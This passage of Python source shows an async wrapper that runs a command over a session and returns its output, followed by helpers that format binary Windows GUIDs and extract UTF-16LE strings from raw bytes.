        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _format_guid(data: bytes) -> str:
    """Format a 16-byte binary GUID as a string.

    Converts the mixed-endian GUID format used in Windows structures
    to the standard ``{xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx}`` format.
    """
    if len(data) < 16:
        return ""

    part1 = struct.unpack_from("<I", data, 0)[0]
    part2 = struct.unpack_from("<H", data, 4)[0]
    part3 = struct.unpack_from("<H", data, 6)[0]
    part4 = data[8:10].hex()
    part5 = data[10:16].hex()

    return f"{part1:08x}-{part2:04x}-{part3:04x}-{part4}-{part5}"


def _extract_utf16_strings(
    data: bytes, min_length: int = 4,
) -> list[str]:
    """Extract plausible UTF-16LE strings from binary data.

    Args:
        data:       Raw bytes to search.
        min_length: Minimum string length to include.

    Returns:
        List of decoded strings.
    """
    strings: list[str] = []
    pattern = re.compile(
        rb'(?:[\x20-\x7E]\x00){' + str(min_length).encode() + rb',}',
    )

    for match in pattern.finditer(data):
        try:
            decoded = match.group().decode("utf-16-le").strip("\x00")
            if decoded:
                strings.append(decoded)
        except (UnicodeDecodeError, ValueError):
            continue

    return strings
